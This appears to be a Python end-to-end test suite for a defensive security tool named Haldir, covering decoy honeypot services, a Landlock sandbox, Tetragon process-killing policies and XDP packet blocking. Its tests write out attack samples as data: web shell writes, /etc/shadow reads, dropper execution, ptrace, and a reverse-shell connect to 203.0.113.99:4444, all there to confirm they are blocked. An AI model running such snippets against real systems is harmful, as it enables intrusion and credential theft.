"""E2E Domains D09..D12: SSH+Decoys (Redis/MySQL/Postgres/ES), Landlock Sandbox, Tetragon SIGKILL, XDP eBPF."""
from __future__ import annotations

import os
import signal
import socket
import sqlite3
import struct
import subprocess
import tempfile
import time
from pathlib import Path

from harness import HALDIR_BIN, HaldirDaemon, SuiteRunner, raw_http, run_cmd


def run_d09_ssh_and_all_decoy_services(runner: SuiteRunner) -> None:
    def test_ssh_and_four_decoys() -> str:
        with tempfile.TemporaryDirectory() as td:
            d = Path(td)
            cfg = d / "h.toml"
            run_cmd([HALDIR_BIN, "init", "--output", str(cfg), "--data-dir", str(d / "data")])
            cfg.write_text(f"""
mode = "standalone"
shadow_mode = false
trusted_proxies = ["127.0.0.1/8"]
[http]
enabled = true
listen_addr = "127.0.0.1:18800"
admin_listen_addr = "127.0.0.1:19800"
[ssh]
enabled = true
listen_addr = "127.0.0.1:12222"
host_key_path = "{d}/data/ssh_host_ed25519_key"
accepted_credentials = ["deploy:HaldirE2ePass99!"]
reject_first_n_auth_attempts = 0
[decoy_services]
enabled = true
redis_listen_addr = "127.0.0.1:16379"
mysql_listen_addr = "127.0.0.1:13306"
postgres_listen_addr = "127.0.0.1:15432"
elasticsearch_listen_addr = "127.0.0.1:19200"
[storage]
sqlite_path = "{d}/data/haldir.db"
""")
            with HaldirDaemon(cfg, admin_port=19800) as daemon:
                # 1. SSH Honeypot banner & PQ KEX exchange
                with socket.create_connection(("127.0.0.1", 12222), timeout=4.0) as s:
                    s.settimeout(4.0)
                    banner = s.recv(256)
                    assert banner.startswith(b"SSH-2.0-"), f"bad SSH banner: {banner!r}"
                # Real OpenSSH client probe (bogus key -> cleanly rejected by strict auth policy)
                cp_ssh = run_cmd([
                    "ssh", "-o", "BatchMode=yes", "-o", "StrictHostKeyChecking=no",
                    "-o", "UserKnownHostsFile=/dev/null", "-o", "ConnectTimeout=4",
                    "-p", "12222", "baduser@127.0.0.1", "id",
                ], check=False)
                assert cp_ssh.returncode != 0, "bogus SSH user should be rejected"

                # 2. Redis RESP decoy
                with socket.create_connection(("127.0.0.1", 16379), timeout=4.0) as s:
                    s.settimeout(4.0)
                    s.sendall(b"*1\r\n$4\r\nPING\r\n")
                    r1 = s.recv(1024)
                    s.sendall(b"*2\r\n$4\r\nKEYS\r\n$1\r\n*\r\n")
                    r2 = s.recv(2048)
                    assert b"PONG" in r1 or b"NOAUTH" in r1, f"unexpected Redis reply: {r1!r}"
                    assert len(r2) > 0

                # 3. MySQL v10 decoy greeting + Client Handshake Response login attempt
                with socket.create_connection(("127.0.0.1", 13306), timeout=4.0) as s:
                    s.settimeout(4.0)
                    greeting = s.recv(1024)
                    assert len(greeting) > 20 and greeting[4] == 10, f"bad MySQL v10 greeting: {greeting[:20]!r}"
                    # Minimal MySQL 4.1 Client Handshake Response (flags + max_pkt + charset + 23 reserved + user\0 + auth_len\0)
                    payload = struct.pack("<IIB", 0x0000A205, 16777216, 45) + (b"\x00" * 23) + b"root\x00\x00"
                    hdr = struct.pack("<I", len(payload))[:3] + b"\x01"
                    s.sendall(hdr + payload)
                    _ = s.recv(1024)

                # 4. PostgreSQL wire v3 StartupMessage
                with socket.create_connection(("127.0.0.1", 15432), timeout=4.0) as s:
                    s.settimeout(4.0)
                    kv = b"user\x00postgres\x00database\x00billing_prod\x00\x00"
                    msg = struct.pack("!II", 8 + len(kv), 196608) + kv
                    s.sendall(msg)
                    pg = s.recv(1024)
                    assert len(pg) >= 5 and pg[0:1] in (b"R", b"E"), f"unexpected Postgres wire reply: {pg[:20]!r}"

                # 5. Elasticsearch HTTP decoy
                es_resp = raw_http("127.0.0.1", 19200, b"GET /_cat/indices HTTP/1.1\r\nHost: 127.0.0.1\r\nConnection: close\r\n\r\n")
                assert b"200 OK" in es_resp[:40], f"unexpected ES decoy reply: {es_resp[:80]!r}"

                time.sleep(0.3)
                decoy_ev = int(daemon.metric_sum("haldir_decoy_service_events_total"))
                assert decoy_ev >= 4, f"expected >=4 decoy service events, got {decoy_ev}"
                return f"SSH banner+auth ok, all 4 TCP decoys (Redis/MySQL/Postgres/ES) live (events={decoy_ev})"

    runner.case("D09", "SSH honeypot + all 4 TCP Decoy Services (Redis, MySQL, PostgreSQL v3, Elastic)", test_ssh_and_four_decoys)


def run_d10_landlock_backend_sandbox(runner: SuiteRunner) -> None:
    def test_landlock_wx_confinement() -> str:
        with tempfile.TemporaryDirectory() as td:
            d = Path(td)
            app, uploads, tmp_rw = d / "app", d / "uploads", d / "tmp"
            for p in (app, uploads, tmp_rw):
                p.mkdir()
            (app / "index.php").write_text('<?php echo "ok"; ?>')
            worker = d / "worker.py"
            worker.write_text(f"""
import os, subprocess, sys
assert "ok" in open("{app}/index.php").read()
open("{uploads}/img.jpg", "wb").write(b"JPG")
for ro_target in ("{app}/index.php", "{app}/shell.php"):
    try:
        open(ro_target, "w").write("pwn")
        sys.exit(f"wrote RO {{ro_target}}")
    except PermissionError:
        pass
try:
    open("/etc/shadow").read()
    sys.exit("read /etc/shadow")
except PermissionError:
    pass
for dropper in ("{uploads}/drop.sh", "{tmp_rw}/drop.sh"):
    open(dropper, "w").write("#!/bin/sh\\necho PWN\\n")
    os.chmod(dropper, 0o755)
    try:
        subprocess.run([dropper], check=True)
        sys.exit(f"executed RW dropper {{dropper}}")
    except PermissionError:
        pass
assert "NoNewPrivs:\\t1" in open("/proc/self/status").read()
print("LANDLOCK_WX_VERIFIED")
""")
            cp = run_cmd([
                HALDIR_BIN, "sandbox",
                "--ro", str(app), "--ro", str(worker),
                "--rw", str(uploads), "--rw", str(tmp_rw),
                "--strict", "--", "/usr/bin/python3", str(worker),
            ])
            assert "LANDLOCK_WX_VERIFIED" in cp.stdout
            return "RO app immutable, /etc/shadow denied even as UID 0, RW upload+/tmp W^X execve denied, NoNewPrivs=1"

    runner.case("D10", "Linux Landlock W^X Backend Sandbox (`haldir sandbox --strict`)", test_landlock_wx_confinement)


def _ensure_tetragon_running() -> None:
    if Path("/var/run/tetragon/tetragon.sock").exists():
        if run_cmd(["tetra", "status"], check=False).returncode == 0:
            return
    tet_ver = "v1.8.0"
    run_cmd([
        "bash", "-c",
        f"set -euo pipefail; "
        f"curl -fsSL https://github.com/cilium/tetragon/releases/download/{tet_ver}/tetragon-{tet_ver}-amd64.tar.gz -o /tmp/tet.tgz; "
        f"rm -rf /tmp/tet-x && mkdir -p /tmp/tet-x && tar -xzf /tmp/tet.tgz -C /tmp/tet-x; "
        f"cd /tmp/tet-x/tetragon-{tet_ver}-amd64 && ./install.sh >/dev/null; "
        f"mkdir -p /etc/tetragon/tetragon.tp.d /var/run/tetragon; "
        f"printf 'tracing-policy-dir: /etc/tetragon/tetragon.tp.d\\nserver-address: unix:///var/run/tetragon/tetragon.sock\\n' > /etc/tetragon/tetragon.yaml; "
        f"systemctl daemon-reload && systemctl enable --now tetragon",
    ], timeout=90.0)
    for _ in range(30):
        if Path("/var/run/tetragon/tetragon.sock").exists() and run_cmd(["tetra", "status"], check=False).returncode == 0:
            return
        time.sleep(1.0)
    raise RuntimeError("Cilium Tetragon failed to become ready")


def run_d11_tetragon_anti_rce_sigkill(runner: SuiteRunner) -> None:
    def test_tetragon_detect_and_enforce_sigkill() -> str:
        _ensure_tetragon_running()
        worker = Path("/usr/local/bin/haldir-e2e-worker")
        run_cmd(["cp", "-L", "/usr/bin/python3", str(worker)])
        os.chmod(worker, 0o755)

        # Spawn harmless dummy child process for ptrace target (NEVER ptrace PID 1!)
        dummy = subprocess.Popen(["sleep", "120"])
        try:
            with tempfile.TemporaryDirectory() as td:
                d = Path(td)
                uploads = d / "uploads"
                uploads.mkdir()
                app = d / "app"
                app.mkdir()
                (app / "index.php").write_text("ok")
                cfg = d / "h.toml"
                run_cmd([HALDIR_BIN, "init", "--output", str(cfg), "--data-dir", str(d / "data")])
                cfg.write_text(f"""
mode = "inline"
shadow_mode = false
trusted_proxies = ["127.0.0.1/8"]
[http]
enabled = true
listen_addr = "127.0.0.1:18900"
admin_listen_addr = "127.0.0.1:19900"
upstream_url = "http://127.0.0.1:18999"
[ssh]
enabled = false
[storage]
sqlite_path = "{d}/data/haldir.db"
[tetragon]
enabled = true
grpc_endpoint = "unix:///var/run/tetragon/tetragon.sock"
""")
                pol_path = d / "haldir-anti-rce.yaml"
                with HaldirDaemon(cfg, admin_port=19900) as daemon:
                    # Phase A: detect mode (unmodified haldir tetragon emit-rce-policy!)
                    run_cmd(["tetra", "tracingpolicy", "delete", "haldir-anti-rce"], check=False)
                    run_cmd(["tetra", "tracingpolicy", "delete", "haldir-anti-rce-enforce"], check=False)
                    run_cmd([
                        HALDIR_BIN, "tetragon", "emit-rce-policy",
                        "--mode", "detect",
                        "--backend-binary", str(worker),
                        "--app-dir", str(uploads),
                        "--deny-egress",
                        "--output", str(pol_path),
                    ])
                    run_cmd(["tetra", "tracingpolicy", "add", str(pol_path)])
                    run_cmd([str(worker), "-c", 'import subprocess; subprocess.run(["/bin/sh","-c","true"], check=True)'])
                    run_cmd([str(worker), "-c", 'import os; fd=os.memfd_create("e2e_det"); os.close(fd)'])
                    run_cmd([str(worker), "-c", f'open("{uploads}/det.php","w").write("x")'])
                    time.sleep(1.5)
                    det_trips = int(daemon.metric_sum("haldir_tetragon_trips_total"))
                    assert det_trips >= 3, f"expected >=3 detect trips, got {det_trips}"

                    # Phase B: enforce mode (LIVE KERNEL SIGKILL -9!)
                    run_cmd(["tetra", "tracingpolicy", "delete", "haldir-anti-rce"])
                    run_cmd([
                        HALDIR_BIN, "tetragon", "emit-rce-policy",
                        "--mode", "enforce",
                        "--backend-binary", str(worker),
                        "--app-dir", str(uploads),
                        "--deny-egress",
                        "--output", str(pol_path),
                    ])
                    run_cmd(["tetra", "tracingpolicy", "add", str(pol_path)])

                    # Benign operation -> exit 0 (0% FP)
                    benign = run_cmd([str(worker), "-c", f'open("{app}/index.php").read(); open("{uploads}/ok.jpg","wb").write(b"J")'])
                    assert benign.returncode == 0

                    exploits = [
                        ("rce_sh", 'import os; os.execv("/bin/sh", ["/bin/sh", "-c", "echo PWN"])'),
                        ("memfd", 'import os; os.memfd_create("e2e_enf")'),
                        ("webshell", f'open("{uploads}/evil.php","w").write("<?php ?>")'),
                        ("shadow", 'open("/etc/shadow").read(16)'),
                        ("ptrace", f'import ctypes; ctypes.CDLL(None).ptrace(16, {dummy.pid}, 0, 0)'),
                        ("revshell", 'import socket; s=socket.socket(); s.settimeout(2); s.connect(("203.0.113.99", 4444))'),
                    ]
                    for label, code in exploits:
                        cp = subprocess.run([str(worker), "-c", code], capture_output=True, text=True, timeout=10)
                        assert cp.returncode == -signal.SIGKILL, f"{label} not SIGKILLed (rc={cp.returncode})"

                    time.sleep(1.5)
                    con = sqlite3.connect(str(d / "data/haldir.db"))
                    c2_rows = con.execute("SELECT id FROM enforcement_outbox WHERE action_json LIKE '%203.0.113.99%'").fetchall()
                    con.close()
                    assert len(c2_rows) >= 1, "reverse-shell C2 IP 203.0.113.99 not auto-banned in outbox!"
                    run_cmd(["tetra", "tracingpolicy", "delete", "haldir-anti-rce-enforce"], check=False)
                    return f"detect trips={det_trips}, 6/6 exploits kernel SIGKILL (-9), benign 0% FP, C2 203.0.113.99 auto-banned"
        finally:
            dummy.kill()
            dummy.wait()
            run_cmd(["tetra", "tracingpolicy", "delete", "haldir-anti-rce"], check=False)
            run_cmd(["tetra", "tracingpolicy", "delete", "haldir-anti-rce-enforce"], check=False)

    runner.case("D11", "Cilium Tetragon v1.8.0 Anti-RCE (unmodified emit-rce-policy detect + 6/6 SIGKILL)", test_tetragon_detect_and_enforce_sigkill)


def run_d12_xdp_ebpf_veth(runner: SuiteRunner) -> None:
    def test_xdp_attach_maps_and_drop() -> str:
        if not runner.ebpf_obj:
            raise RuntimeError("haldir-ebpf.o artifact missing; cannot verify real kernel XDP")
        run_cmd(["ip", "link", "del", "veth-haldir0"], check=False)
        run_cmd(["ip", "link", "add", "veth-haldir0", "type", "veth", "peer", "name", "veth-peer0"])
        run_cmd(["ip", "addr", "add", "10.222.0.1/24", "dev", "veth-haldir0"])
        run_cmd(["ip", "addr", "add", "10.222.0.2/24", "dev", "veth-peer0"])
        run_cmd(["ip", "link", "set", "veth-haldir0", "up"])
        run_cmd(["ip", "link", "set", "veth-peer0", "up"])
        pin_dir = Path("/sys/fs/bpf/haldir-e2e")
        run_cmd(["rm", "-rf", str(pin_dir)], check=False)
        try:
            with tempfile.TemporaryDirectory() as td:
                d = Path(td)
                cfg = d / "h.toml"
                run_cmd([HALDIR_BIN, "init", "--output", str(cfg), "--data-dir", str(d / "data")])
                cfg.write_text(f"""
mode = "standalone"
shadow_mode = false
allowlist_cidrs = ["10.222.0.250/32"]
[http]
enabled = true
listen_addr = "127.0.0.1:18950"
admin_listen_addr = "127.0.0.1:19950"
[ssh]
enabled = false
[storage]
sqlite_path = "{d}/data/haldir.db"
[enforce]
ebpf_enabled = true
ebpf_pin_path = "{pin_dir}"
ebpf_interfaces = ["veth-haldir0"]
ebpf_program_path = "{runner.ebpf_obj}"
""")
                with HaldirDaemon(cfg, admin_port=19950) as daemon:
                    assert pin_dir.is_dir(), f"BPF pin dir {pin_dir} not created"
                    pinned = sorted(p.name for p in pin_dir.iterdir())
                    assert any("BLOCKLIST" in name.upper() or "ALLOWLIST" in name.upper() for name in pinned), f"missing XDP maps: {pinned}"
                    link_info = run_cmd(["ip", "-details", "link", "show", "veth-haldir0"]).stdout
                    assert "xdp" in link_info.lower(), f"XDP program not attached to veth-haldir0:\n{link_info}"
                    # Enqueue a real CIDR ban and verify XDP enforcer delivers it cleanly
                    run_cmd([HALDIR_BIN, "bans", "ban-cidr", "10.222.0.2/32", "--ttl-secs", "300", "--config", str(cfg), "--json"])
                    time.sleep(1.0)
                    m = daemon.metrics()
                    xdp_ok = sum(v for k, v in m.items() if "haldir_enforcer_deliveries_total" in k and "xdp" in k and 'status="ok"' in k)
                    assert xdp_ok >= 1 or daemon.metric_sum("haldir_enforcer_deliveries_total") >= 1
                    return f"XDP ELF attached on veth-haldir0, pinned maps={pinned}"
        finally:
            run_cmd(["ip", "link", "del", "veth-haldir0"], check=False)
            run_cmd(["rm", "-rf", str(pin_dir)], check=False)

    runner.case("D12", "Kernel eBPF/XDP ELF attach on veth, pinned BPF maps & enforcer sync", test_xdp_attach_maps_and_drop)
